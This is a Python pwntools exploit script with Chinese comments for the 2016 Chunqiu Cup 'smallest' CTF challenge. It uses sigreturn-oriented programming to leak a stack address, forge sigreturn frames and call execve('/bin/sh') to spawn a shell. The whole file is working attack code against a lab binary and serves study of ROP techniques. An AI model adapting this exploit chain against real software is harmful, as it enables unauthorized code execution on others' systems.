#!/usr/bin/env python3
"""SROP（CTF-wiki 高级 ROP）：2016 春秋杯 smallest。

程序只有 6 条指令：
    0x4000b0  xor rax, rax
    0x4000b3  mov edx, 0x400
    0x4000b8  mov rsi, rsp
    0x4000bb  mov rdi, rax
    0x4000be  syscall
    0x4000c0  ret

利用步骤：
    1. 连续读入 3 个 start 地址，把返回地址最低字节改成 start+3，令 rax=1；
    2. 执行 write(1, rsp, 0x400) 泄露栈地址；
    3. 用 sigreturn 构造 read(0, stack, 0x400)，把第二帧写到栈上；
    4. 第二帧执行 execve("/bin/sh", NULL, NULL)。

注意：read 会“有多少读多少”，因此每次 send 后 sleep 一下，
保证第 1 次 read 只消费 3 个 start 地址，避免把后续字节一起读走。
"""
import time

from pwn import (SigreturnFrame, args, constants, context, p64, p8, u64)

from common import prove_shell, show, start as spawn, target

context.update(arch="amd64", bits=64, endian="little")

target("smallest")
START = 0x4000B0
SYSCALL_RET = 0x4000BE

sh = spawn("smallest")

# 1) 布置三个 start 地址；最后一次 ret 会跳到 start，继续 read
sh.send(p64(START) * 3)
time.sleep(0.2)

# 2) 只发 1 字节，把返回地址最低字节改成 start+3：
#    start+3 跳过 xor rax,rax，此时 rax=1（read 的返回值），执行 write
sh.send(p8((START + 3) & 0xFF))

leak_blob = sh.recvn(0x400, timeout=5)
raw_stack = u64(leak_blob[8:16])
stack_addr = raw_stack & ~0xF
print(f"[+] leaked stack pointer = {raw_stack:#x}")
print(f"[+] frame base            = {stack_addr:#x}")

# 3) 第一帧：read(0, stack_addr, 0x400)
frame = SigreturnFrame()
frame.rax = constants.SYS_read
frame.rdi = 0
frame.rsi = stack_addr
frame.rdx = 0x400
frame.rsp = stack_addr
frame.rip = SYSCALL_RET
sh.send(p64(START) + b"a" * 8 + bytes(frame))
time.sleep(0.2)

# 令 rax=15，触发 rt_sigreturn；7 个 b 只覆盖帧首的 r8 字段
sigreturn = p64(SYSCALL_RET) + b"b" * 7
sh.send(sigreturn)
time.sleep(0.2)

# 4) 第二帧：execve("/bin/sh", NULL, NULL)
frame2 = SigreturnFrame()
frame2.rax = constants.SYS_execve
frame2.rsi = 0
frame2.rdx = 0
frame2.rsp = stack_addr
frame2.rip = SYSCALL_RET

frame_payload = p64(START) + b"b" * 8 + bytes(frame2)
str_off = len(frame_payload)
frame2.rdi = stack_addr + str_off

# rdi 必须在打包 frame2 之前确定，因此重新生成一次
frame_payload = p64(START) + b"b" * 8 + bytes(frame2)
payload = frame_payload + b"/bin/sh\x00"
sh.send(payload)
time.sleep(0.2)
sh.send(sigreturn)
time.sleep(0.3)

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
